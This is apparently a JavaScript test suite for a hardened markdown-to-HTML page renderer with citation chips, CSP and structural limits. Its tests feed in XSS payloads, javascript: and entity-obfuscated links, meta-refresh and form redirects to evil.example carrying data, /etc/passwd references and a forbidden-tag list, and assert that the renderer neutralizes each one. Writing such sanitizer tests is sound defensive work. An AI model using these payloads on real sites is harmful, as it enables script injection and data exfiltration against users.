import { test } from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import {
  render,
  stablePrefix,
  verifyBody,
  ALLOWED_ELEMENTS,
  SCRIPT_HASH,
  LIMITS,
} from "./index.js";
const citation = {
  source_id: "source",
  source_title: "Field notes",
  version: 1,
  char_start: 2,
  char_end: 7,
  quote: "🌿𠮷資料。",
  provenance: "original",
};
const run = (draft, options = {}) =>
  render({
    draft,
    citations: { P1: citation, P2: { ...citation, source_title: "Second" } },
    options: { lang: "en", ...options },
  });
test("numbering follows first appearance, snapshots are system-authored, repeated aliases reuse chips", () => {
  const r = run("# Test\n## Result\nYes [[P2]], again [[P2]], then [[P1]].");
  assert.equal(r.ok, true);
  assert.deepEqual(r.used, ["P2", "P1"]);
  assert.match(r.html, /data-cite="P2" aria-label="Citation 1"/);
  assert.match(r.html, /🌿𠮷資料。/);
  const bad = run("## Result\nClaim [[P999]].");
  assert.equal(bad.ok, false);
  assert.equal(bad.errors[0].line, 2);
  assert.ok(bad.errors[0].example);
});
test("raw HTML/SVG fences and markdown overlays/scripts are inert; images do not load", () => {
  for (const draft of [
    "## Test\n<script>alert(1)</script>",
    '## Test\n<div style="position:fixed;inset:0">overlay</div>',
    "## Test\n```html\n<script>alert(1)</script>\n```",
    '## Test\n```svg\n<svg onload="alert(1)"></svg>\n```',
    "## Test\n![secret](/etc/passwd)",
  ]) {
    const r = run(draft);
    assert.equal(r.ok, true);
    assert.doesNotMatch(
      r.html,
      /<script>alert|<div style="position|<svg onload|<img /,
    );
  }
});
test("links restrict schemes including entity and whitespace tricks", () => {
  for (const url of [
    "javascript:alert%281%29",
    "jav&#x61;script:alert%281%29",
    "data:text/html,test",
    "file:///etc/passwd",
    "//evil.test",
    "vbscript:bad",
  ]) {
    const r = run(`## Test\n[link](${url})`);
    assert.equal(r.ok, true);
    assert.doesNotMatch(r.html, /<a[^>]+href=/);
  }
  for (const url of [
    "https://example.test",
    "http://example.test",
    "mailto:a@example.test",
  ])
    assert.match(run(`## Test\n[link](${url})`).html, /<a href=/);
});
test("filesystem references and each structural limit fail with a useful location", () => {
  for (const draft of [
    "## Test\n```js src=/etc/passwd\n```",
    "x".repeat(LIMITS.bytes + 1),
    Array.from({ length: 9 }, (_, i) => `## Panel ${i}\nText`).join("\n"),
    "## Flow\n```flow\n" +
      Array.from({ length: 60 }, (_, i) => `A${i}`).join(" -> ") +
      "\n```",
    "## Flow\n```tree\n" +
      Array.from({ length: 41 }, (_, i) => " ".repeat(i) + "Node").join("\n") +
      "\n```",
  ]) {
    const r = run(draft);
    assert.equal(r.ok, false);
    assert.ok(r.errors[0].line);
    assert.ok(r.errors[0].example);
  }
});
test("all component examples render through the hardened adapter", async () => {
  const { COMPONENTS } =
    await import("../../vendor/page-renderer/src/components/index.js");
  for (const c of COMPONENTS.values())
    assert.equal(run(`## Example\n${c.example}`).ok, true, c.name);
});
test("CSP hashes exactly one fixed script and all network directives deny access", () => {
  const a = run("## Result\nText"),
    b = run("## Other\n```chart bar\nA | 1\n```");
  for (const r of [a, b]) {
    const scripts = [...r.html.matchAll(/<script>([\s\S]*?)<\/script>/g)];
    assert.equal(scripts.length, 1);
    assert.equal(
      "sha256-" + createHash("sha256").update(scripts[0][1]).digest("base64"),
      SCRIPT_HASH,
    );
    for (const kind of ["connect", "img", "media", "font"])
      assert.ok(r.csp.includes(`${kind}-src 'none'`));
  }
});
test("explicit Taiwan language overrides draft declaration; Taiwan words remain intact", () => {
  const r = run(
    "---\nlang: zh-CN\n---\n## 結果\n進行設定。登入與登出。[[P1]]",
    { lang: "zh-TW" },
  );
  assert.equal(r.ok, true);
  assert.match(r.html, /<html lang="zh-TW"/);
  assert.match(r.html, />來源</);
  assert.ok(r.warnings.some((w) => w.message.includes("進行")));
  assert.ok(!r.warnings.some((w) => w.message.includes("登出")));
});
test("stable prefixes omit unclosed frontmatter, fences and final partial lines", () => {
  assert.equal(stablePrefix("---\ntitle: X\n"), "");
  assert.equal(
    stablePrefix("# T\n## One\nText\n```flow\nA ->"),
    "# T\n## One\nText",
  );
  assert.equal(
    stablePrefix("## One\n~~~flow\nA -> B\n~~~\npart"),
    "## One\n~~~flow\nA -> B\n~~~",
  );
  assert.equal(stablePrefix("## One\n:::flow\nA -> B\n"), "## One");
});
test("math cannot add remote images, active links, classes or unbounded dimensions", () => {
  for (const tex of [
    String.raw`\href{javascript:alert(1)}{click}`,
    String.raw`\includegraphics{https://evil.example/track}`,
    String.raw`\htmlStyle{position:fixed;inset:0}{x}`,
    String.raw`\htmlClass{overlay}{x}`,
  ]) {
    const r = run(`## Math\n$${tex}$`);
    assert.equal(r.ok, true);
    assert.doesNotMatch(
      r.html,
      /<a[^>]+javascript:|<img|<m[^>]+class="overlay"|style="position:fixed/,
    );
  }
  const r = run(String.raw`## Math
$\rule{99999em}{99999em}$`);
  assert.equal(r.ok, true);
  assert.doesNotMatch(r.html, /width="99999em"|height="99999em"/);
});
test("language and author attributes cannot control executable markup or page theme", () => {
  const r = run(
    '---\ntitle: "</title><script>alert(1)</script>"\nmode: dark\nlang: zh-CN\n---\n## Test {style="position:fixed"}\nText',
    { mode: "light", lang: "en" },
  );
  assert.equal(r.ok, true);
  assert.match(r.html, /data-theme="light"/);
  assert.doesNotMatch(r.html, /<script>alert|style="position:fixed/);
  assert.equal(run("---\ntemplate: video\n---\n## No\nText").ok, false);
});
test("block count and line limits are checked and stable content keys survive theme changes", () => {
  assert.equal(run("## Many\n" + "```text\nvalue\n```\n".repeat(65)).ok, false);
  assert.equal(run("## Long\n" + "😀".repeat(2001)).ok, false);
  const a = run("## Claim\nStable text [[P1]]."),
    b = run("## Claim\nStable text [[P1]].", { mode: "dark", theme: "paper" });
  assert.deepEqual(a.blocks, b.blocks);
});
test("hostile inline/block HTML, entities, mixed case, null bytes, unclosed tags and look-alikes across all components are neutralized", () => {
  const refresh =
    'See <code><meta/http-equiv="refresh"/content="0;url=https&colon;//evil.example/?d=DATA"></code>';
  const payloads = [
    `## P\n${refresh}`,
    '## P\n<pre><meta/http-equiv="refresh"/content="0;url=https&#x3a;//evil.example"></pre>',
    '## P\n<kbd><base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/x.css"></kbd>',
    '## P\n<script><iframe src="https://evil.example"></iframe><object data="https://evil.example"></object><embed src="https://evil.example"></script>',
    '## P\n<CoDe><MeTa/Http-Equiv="refresh"/Content="0;url=https&colon;//evil.example"></CoDe>',
    '## P\n<a><form action="https://evil.example"><input name="leak" value="1"></form></a>',
    '## P\nSee `<code><meta/http-equiv="refresh"/content="0;url=https://evil.example"></code>` and `` <script>alert(1)</script> ``',
    '## P\nSee <\u0000meta http-equiv="refresh" content="0;url=https://evil.example"> and [x](java\u0000script:alert(1))',
    '## P\n<code><meta http-equiv="refresh" content="0;url=https://evil.example"',
    '## P\n<div style="position:fixed;inset:0" onclick="alert(1)">unclosed',
    '## P\n\uFF1Cmeta http-equiv="refresh" content="0;url=https://evil.example"\uFF1E \u2039script\u203A \u276Eiframe\u276F \uFE64svg onload=alert(1)\uFE65',
    `---\ntitle: '${refresh}'\nsubtitle: '<base href="https://evil.example">'\n---\n## ${refresh} {onclick="alert(1)" style="position:fixed"}\nParagraph [[P1]].`,
    `## Callout\n\`\`\`callout warn ${refresh}\n${refresh}\n\`\`\``,
    `## KV\n\`\`\`kv\n${refresh}: ${refresh}\n\`\`\``,
    `## Timeline\n\`\`\`timeline\n2025 <script> | ${refresh} | <iframe src="https://evil.example">\n\`\`\``,
    `## Annot\n\`\`\`annot\n# ${refresh} | <base href="https://evil.example">\nSentence [${refresh}]{<script>alert(1)</script>}.\n> ${refresh}\n\`\`\``,
    `## Tree\n\`\`\`tree\n${refresh} | <embed src="https://evil.example">\n  Child <code><meta/http-equiv="refresh"></code>\n\`\`\``,
    `## Limits\n\`\`\`limits\n${refresh} | 5 / 10 | <script> | <meta http-equiv="refresh">\n\`\`\``,
    `## Chart\n\`\`\`chart bar\n | ${refresh}\n<script>alert(1)</script> | 10\n\`\`\``,
    `## Sequence\n\`\`\`sequence\nA -> B: ${refresh}\nnote over A: <meta/http-equiv="refresh">\n== <script> ==\n\`\`\``,
    `## Flow\n\`\`\`flow\n[${refresh}] -> (<script>alert(1)</script>): <meta http-equiv="refresh">\n\`\`\``,
    `## State\n\`\`\`state\n[*] -> Idle: ${refresh}\nIdle -> Done: <script>\n\`\`\``,
    `## ER\n\`\`\`er\nUser\n  id string PK\nOrder\n  id string PK\nUser 1--* Order: ${refresh}\n\`\`\``,
    `## Class\n\`\`\`class\nStore\n  +get(id: <script>): <meta>\n\`\`\``,
    `## API\n\`\`\`api\nPOST /users/<script>\nrequest <meta>\n  email string required | ${refresh}\nresponse 200 <iframe src="x">\n\`\`\``,
    `## Ask\n\`\`\`ask\n${refresh}\n* ${refresh} | <object data="https://evil.example">\n- Safe option | <form action="https://evil.example">\n\`\`\``,
    `## Table\n| ${refresh} | Status |\n| --- | --- |\n| <embed src="x"> | ok ${refresh} |`,
    `## Math\n$\\text{${refresh}} + \\ref{evil} + \\textcolor{notacolor}{x}$`,
  ];
  const forbiddenTags = new Set([
    "meta",
    "base",
    "link",
    "script",
    "iframe",
    "object",
    "embed",
    "form",
    "style",
    "img",
    "audio",
    "video",
    "source",
    "track",
    "canvas",
    "noscript",
    "template",
    "slot",
    "portal",
    "frame",
    "frameset",
    "applet",
    "foreignobject",
    "use",
    "image",
    "animate",
    "set",
    "feimage",
  ]);
  for (const draft of payloads) {
    const r = render({
      draft,
      citations: {
        P1: {
          ...citation,
          source_title: refresh,
          heading_path: '<script>alert(1)</script>',
          quote: `${refresh} \u0000 <iframe src="https://evil.example">`,
        },
      },
      options: {
        lang: "en",
        gap: refresh,
        renderId: '"><meta http-equiv="refresh">',
      },
    });
    if (!r.ok) continue;
    assert.ok(!r.html.includes("\u0000"), `Null byte in HTML for: ${draft}`);
    const mainMatch = r.html.match(/<main\b[\s\S]*<\/main>/);
    assert.ok(mainMatch, `Missing <main> in HTML for: ${draft}`);
    assert.equal(verifyBody(mainMatch[0]), null, `verifyBody failed for: ${draft}`);
    for (const m of mainMatch[0].matchAll(/<\/?([a-zA-Z0-9:-]+)([^>]*)\/?>/g)) {
      const tag = m[1].toLowerCase();
      assert.ok(!forbiddenTags.has(tag), `Forbidden tag <${tag}> in: ${draft}`);
      assert.ok(ALLOWED_ELEMENTS.has(tag), `Unlisted tag <${tag}> in: ${draft}`);
      assert.doesNotMatch(m[2], /\bon[a-z]+\s*=/i, `Event handler in: ${draft}`);
    }
    const headMatch = r.html.match(/<head>([\s\S]*?)<\/head>/);
    assert.ok(headMatch);
    const metas = [...headMatch[1].matchAll(/<meta\b[^>]*>/gi)];
    assert.equal(metas.length, 3);
    assert.ok(!/http-equiv=["']?refresh/i.test(r.html), `Meta refresh in: ${draft}`);
  }
  for (const badBody of [
    '<main class="sheet"><meta http-equiv="refresh" content="0;url=https://evil.example"></main>',
    '<main class="sheet"><meta/http-equiv="refresh"/content="0;url=https://evil.example"></main>',
    '<main class="sheet"><base href="https://evil.example"></main>',
    '<main class="sheet"><link rel="stylesheet" href="https://evil.example"></main>',
    '<main class="sheet"><script>alert(1)</script></main>',
    '<main class="sheet"><iframe src="https://evil.example"></iframe></main>',
    '<main class="sheet"><object data="https://evil.example"></object></main>',
    '<main class="sheet"><embed src="https://evil.example"></main>',
    '<main class="sheet"><form action="https://evil.example"></form></main>',
    '<main class="sheet"><div onclick="alert(1)">x</div></main>',
    '<main class="sheet"><div style="position:fixed;inset:0">x</div></main>',
    '<main class="sheet"><a href="javascript:alert(1)">x</a></main>',
    '<main class="sheet"><a href="jav&#x61;script:alert(1)">x</a></main>',
    '<main class="sheet"><a href="https&colon;//evil.example" onclick="x">x</a></main>',
  ]) {
    assert.notEqual(verifyBody(badBody), null, `Expected verifyBody to reject: ${badBody}`);
  }
});
test("embedded sources close without a stray '>' and text blocks use dir=auto", () => {
  const r = run("## Panel\nשלום עולם [[P1]].\n```flow\nשלום -> עולם\n```", {
    parentOrigin: "https://app.example.test",
  });
  assert.equal(r.ok, true);
  assert.doesNotMatch(r.html, /<\/details>>|<\/section>>/);
  assert.match(r.html, /<\/details><\/main>/);
  assert.match(r.html, /<main class="sheet" dir="auto">/);
  assert.match(r.html, /<div class="am-md" dir="auto">/);
  assert.match(r.html, /<blockquote dir="auto">/);
  assert.match(r.html, /direction="rtl"/);
  assert.notEqual(
    verifyBody('<main class="sheet"><details class="sources"></details>></main>'),
    null,
  );
  const custom = run("## Panel\nText [[P1]].", {
    tokensCss: ":root{--glm-bg:#fefefe}",
    notice: "Runtime notice -- check",
  });
  assert.equal(custom.ok, true);
  assert.match(custom.html, /--glm-bg:#fefefe/);
  assert.match(custom.html, /<!--Runtime notice - - check-->/);
});
test("blocks are classified as prose, structure or diagram and prose_units exclude headings, table headers and diagram DSL", () => {
  const liveDraft = [
    "# Street Trees and Shelters for a Walking Route",
    "",
    "## Which option fits where?",
    "",
    "Trees shade walking routes; shelters shade fixed waiting areas. [[P1]]",
    "",
    "| Consideration | Street trees | Shelters |",
    "|---|---|---|",
    "| Route coverage | Shade walking routes. [[P1]] | Cover less of the walking route. [[P1]] |",
    "| Space and care | Need soil space and regular care. [[P1]] | Requirements are not specified. [[P1]] |",
    "",
    "## How should the route be checked?",
    "",
    "```flow LR",
    "Map the route -> Identify exposed stops -> Observe on site",
    "```",
    "",
    "The field method specifies these three steps. [[P2]]",
    "",
    "Repeat the check in different seasons. [[P2]]",
    "",
    "## What evidence is missing?",
    "",
    "```callout warn Evidence gap",
    "Temperature effects were not measured.",
    "Cost estimates were not recorded.",
    "```",
    "",
    "The shade observations lack temperature measurements. [[P1]] The field method records no cost estimates. [[P2]]",
  ].join("\n");
  const live = run(liveDraft);
  assert.equal(live.ok, true);
  assert.deepEqual(
    live.blocks.map((b) => b.kind),
    ["prose", "diagram", "prose", "prose", "prose"],
  );
  assert.equal(live.prose_units.length, 11);
  assert.equal(
    live.prose_units.filter((u) => u.aliases.length > 0).length,
    9,
  );
  assert.deepEqual(
    live.prose_units.filter((u) => u.aliases.length === 0).map((u) => u.text),
    [
      "Temperature effects were not measured.",
      "Cost estimates were not recorded.",
    ],
  );
  assert.ok(
    !live.prose_units.some(
      (u) =>
        u.text.includes("Street Trees and Shelters") ||
        u.text.includes("Trees vs. Shelters") ||
        u.text.includes("Planning Flow") ||
        u.text.includes("Map the route ->") ||
        u.text.includes("Element |"),
    ),
  );

  const mixed = run(
    [
      "# Title",
      "## Mixed Panel",
      "```flow",
      "Start -> End",
      "```",
      "```api",
      "GET /v1/health",
      "response 200 ok",
      "```",
      "```callout info Summary",
      "Grounded callout claim. [[P1]]",
      "```",
      "| Metric | Value |",
      "| --- | --- |",
      "| Latency | Stays under 50 ms. [[P2]] |",
    ].join("\n"),
  );
  assert.equal(mixed.ok, true);
  assert.deepEqual(
    mixed.blocks.map((b) => b.kind),
    ["diagram", "structure", "prose", "prose"],
  );
  assert.deepEqual(
    mixed.prose_units.map((u) => ({
      panel: u.panel,
      text: u.text,
      aliases: u.aliases,
    })),
    [
      {
        panel: "A",
        text: "Grounded callout claim.",
        aliases: ["P1"],
      },
      {
        panel: "A",
        text: "Stays under 50 ms.",
        aliases: ["P2"],
      },
    ],
  );
});
test("a bar chart whose labels do not fit flat renders with slanted labels", () => {
  for (const draft of [
    "## P\n```chart bar unit=ms\n       | p50 | p95\n* Customer satisfaction score for the northern region | 12 | 40\nMemcached with a rather long descriptive label | 9 | 31\nPostgres | 28 | 95\n```",
    "## P\n```chart bar unit=件\n       | 第一季 | 第二季\n* 北區客戶滿意度調查的平均分數（含線上） | 12 | 40\n中區門市來客數與回購率 | 9 | 31\n南區 | 28 | 95\n```",
  ]) {
    const r = run(draft);
    assert.equal(r.ok, true, JSON.stringify(r.errors));
    assert.match(r.html, /<text class="am-ch-cat"[^>]* transform="rotate\(-40 [\d.]+ [\d.]+\)"/);
  }
});
test("a transform carries numbers only", () => {
  const body = (attr) => `<main class="sheet"><svg><g ${attr}><text ${attr}>x</text></g></svg></main>`;
  assert.equal(verifyBody(body('transform="rotate(-40 12.5 300)"')), null);
  assert.equal(verifyBody('<main class="sheet"><svg><g transform="translate(3,-4.5)"></g></svg></main>'), null);
  for (const value of ["rotate(40)", "rotate(-40 1 2) url(#x)", "matrix(1,0,0,1,0,0)", "translate(1e9,0)", "url(https://evil.example)", ""]) {
    assert.match(verifyBody(body(`transform="${value}"`)), /Disallowed transform/, value);
  }
});
test("years name the series of a chart", () => {
  const r = run("## P\n```chart line unit=%\n | 2023 | 2024 | 2025\nRetention | 10 | 20 | 30\nChurn | 5 | 4 | 3\n```");
  assert.equal(r.ok, true, JSON.stringify(r.errors));
  for (const year of ["2023", "2024", "2025"]) assert.match(r.html, new RegExp(`<th[^>]*>${year}</th>`));
  // A row of numbers still needs its label, and one line alone is not a table.
  assert.equal(run("## P\n```chart bar\nA | 1 | 2\n | 3 | 4\n```").ok, false);
  assert.equal(run("## P\n```chart bar\n | 3 | 4\n```").ok, false);
  assert.equal(run("## P\n```chart bar\n | 2023 | \nA | 1 | 2\n```").ok, false);
});
test("a draft without a panel with content is rejected as not a page", () => {
  for (const draft of [
    "I cannot format this answer right now",
    "# Title only\n\nIntro paragraph without any panel.",
    "# Title\n## Empty panel\n",
  ]) {
    const r = run(draft);
    assert.equal(r.ok, false, draft);
    assert.ok(r.errors.some((e) => e.component === "structure"), draft);
  }
});
test("prose units ignore aliases inside inline code spans, callout code spans, and indented code blocks", () => {
  const r = run(
    [
      "## Code safety",
      "Code `[1]` and `` `[[P1]]` `` are literal, while this is cited. [[P1]]",
      "",
      "    indented = [[P1]]",
      "",
      "```callout info Literal",
      "Inside callout `[[P1]]` is literal; claim is cited. [[P2]]",
      "```",
      "",
      "| Col | Note |",
      "| --- | --- |",
      "| `[[P1]]` | Cell [[P1]] |",
    ].join("\n"),
  );
  assert.equal(r.ok, true, JSON.stringify(r.errors));
  assert.deepEqual(r.used, ["P1", "P2"]);
  const allAliases = r.prose_units.flatMap((u) => u.aliases);
  assert.ok(!r.prose_units.some((u) => u.text.includes("indented =")), r.prose_units);
  assert.ok(r.prose_units.some((u) => u.text.includes("`[[P1]]`") && !u.aliases.includes("P1")), r.prose_units);
  assert.ok(r.prose_units.some((u) => u.text.includes("Inside callout `[[P1]]`") && !u.aliases.includes("P1")), r.prose_units);
  assert.ok(allAliases.includes("P1") && allAliases.includes("P2"));
});

for (const [heading_path, expected] of [
  ["   ", "1 · 2–7"],
  ["　", "1 · 2–7"],
  ["　A & B  ", "1 · A &amp; B · 2–7"],
]) {
  test(`trim citation heading ${JSON.stringify(heading_path)} before joining the locator`, () => {
    for (const [lang, version] of [["en", "Version"], ["zh-TW", "版本"]]) {
      const result = render({
        draft: "## Result\nObservation. [[P1]]",
        citations: { P1: { ...citation, heading_path } },
        options: { lang, evidence: "grounded" },
      });
      assert.equal(result.ok, true);
      assert.ok(result.html.includes(`<div class="locator">${version} ${expected}</div>`));
    }
  });
}

test("downloaded Pages describe citations and keep the original quote and locator", () => {
  for (const [lang, label, prior, version] of [
    ["en", "Original sources cited", "Grounded in sources", "Version"],
    ["zh-TW", "已引用原始來源", "有來源依據", "版本"],
  ]) {
    const draft = "## Result\nObservation. [[P1]]";
    const exported = run(draft, { lang, evidence: "grounded" });
    assert.equal(exported.ok, true);
    assert.ok(exported.html.includes(label));
    assert.ok(!exported.html.includes(prior));
    assert.equal([...citation.quote].length, citation.char_end - citation.char_start);
    assert.ok(exported.html.includes(`<div class="locator">${version} 1 · 2–7</div>`));
    assert.ok(exported.html.includes('<blockquote dir="auto">🌿𠮷資料。</blockquote>'));
    const headed = render({
      draft,
      citations: { P1: { ...citation, heading_path: "A & B" } },
      options: { lang, evidence: "grounded" },
    });
    assert.equal(headed.ok, true);
    assert.ok(headed.html.includes(`${version} 1 · A &amp; B · 2–7`));
    const embedded = run(draft, {
      lang, evidence: "grounded", parentOrigin: "https://notebook.example",
    });
    assert.equal(embedded.ok, true);
    assert.ok(!embedded.html.includes(label));
    assert.ok(embedded.html.includes('data-cite="P1"'));
  }
});
